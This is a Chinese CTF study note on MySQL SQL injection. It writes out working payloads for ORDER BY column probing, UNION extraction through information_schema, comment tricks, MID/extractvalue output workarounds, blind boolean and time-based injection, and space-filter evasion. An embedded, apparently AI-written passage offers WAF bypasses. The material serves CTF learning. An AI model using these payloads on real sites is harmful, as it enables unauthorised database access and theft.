# CTF 笔记

在 MySQL 中，information_schema 是一个元数据库，保存着所有其他数据库的信息。schemata 表记录了所有数据库的名字，字段名就是 schema_name

`union` 合并查询结果

`group_concat(schema_name)` 将多行查询结果合并为字符串

# SQL 最终注入小连招

## 使用 `order by` 探测列数，用于构建 union
操作步骤：

假设原始 URL 是 example.com/products.php?id=1

输入 `1' ORDER BY 1--+`（正常显示）

输入 `1' ORDER BY 2--+`（正常显示）

输入 `1' ORDER BY 3--+`（正常显示）

输入 `1' ORDER BY 4--+`（报错：Unknown column '4' in 'order clause'）

结论： 通过这种方法，你确定了原始查询有 3 个字段。接下来你就可以构造： `1' UNION SELECT 1,2,3--+`

## 关于 --+ 的疑惑

<details>

简单来说：**不加 `+` 号（即空格）在很多情况下会导致注入失败。**

这取决于两个因素：你使用的**数据库类型**以及你**如何发送**请求。

---

### 1. 数据库的“脾气” (语法要求)

* **MySQL:** 非常挑剔。它要求 `--` 后面必须跟着一个**空格**（或者控制字符如换行），否则它不认为这是注释，而会把它当成减号运算，从而导致语法错误。
* **PostgreSQL / SQL Server:** 同样遵循标准，通常也需要那个空格。
* **Oracle:** 稍微宽容一点，但养成带空格的习惯是通用的。

### 2. URL 传输的坑 (为什么用 `+`)

在浏览器地址栏（URL）中，直接打空格会被浏览器处理。如果你直接输入：
`?id=1' order by 3 -- ` (末尾有一个空格)

浏览器在发送请求时，可能会把末尾的空格**直接删掉（Trim）**。

* **发送前：** `-- `
* **服务器接收：** `--` (空格丢了)
* **结果：** MySQL 报错，注入失败。

**这就是 `+` 的作用：** 在 URL 编码规则中，`+` 代表空格。当你输入 `--+` 时，服务器后端接收并解码后，会确保它变成 `-- `（带空格的注释）。

---

### 3. 如果不加 `+` 号，有没有替代方案？

如果你不想用 `+`，或者在某些特殊环境下 `+` 不起作用，你可以尝试：

1. **使用井号 (`#`) —— 仅限 MySQL：**
井号后面不需要空格。但在 URL 中 `#` 有特殊含义（锚点），所以你必须使用它的 URL 编码：**`%23`**。
* 例子：`?id=1' order by 3%23`


2. **手动输入 URL 编码的空格：**
使用 **`%20`** 代替空格。
* 例子：`?id=1' order by 3--%20`


3. **使用闭合符号代替注释：**
如果你不想用注释符，你可以尝试**闭合**掉后面那个原有的单引号。
* 假设原句是：`SELECT * FROM users WHERE id = '$id' LIMIT 1`
* 你的输入：`1' order by 3 and '1'='1`
* 生成的 SQL：`SELECT * FROM users WHERE id = '1' order by 3 and '1'='1' LIMIT 1`
* *这种方法不需要注释符，但构造起来比较烧脑。*



---

### 总结建议

在进行 SQL 注入练习或测试时，最稳妥的“三板斧”写法通常是：

1. **MySQL:** 使用 `--+` 或者 `%23`
2. **其他数据库:** 使用 `--+`

**你想试试看，如果遇到那种会过滤空格的防火墙（WAF），我们该用什么符号来代替 `ORDER BY` 之间的空格吗？**

</details>

## 爆数据库名

`database()`
得到数据库名称sqli

## 爆表名

`group_concat(table_name) from information_schema.tables where table_schema='sqli'`
得到表名 news,flag

## 爆列名

`group_concat(column_name) from information_schema.columns where table_name='flag'`
得到字段名flag

## 获得flag

`group_concat(flag) from sqli.flag`

# 遇到长度不够
## 方法一：MID函数 (同 substr)
MID()函数用于从文本字段中提取字符。 SELECT MID(column_name,start[,length]) FROM table_name;


| 参数 | 描述 |
|:----|:---:|
|column_name|必需。要提取字符的字段。|
|start|必需。规定开始位置（起始值是 1）。|
|length|可选。要返回的字符数。如果省略，则 MID() 函数返回剩余文本。|

- 提取查询结果前16个字符

mid((select flag from flag),1,16)

提取剩余字符

mid((select flag from flag),17)

拼接得到flag

## 方法二：直接select
取巧的方法

extractvalue(1,(select flag from flag))

# 布尔注入
- 原理：爆破法
主要使用两个函数 `length` 和 `substr`

# 时间注入
- 还是爆破法
在布尔注入的基础上使用if(条件语句，真语句(sleep(10))，假语句(任意)) 然后通过Timeout来判断是否正确

# 过滤空格
- 使用 `/**/` 代替空格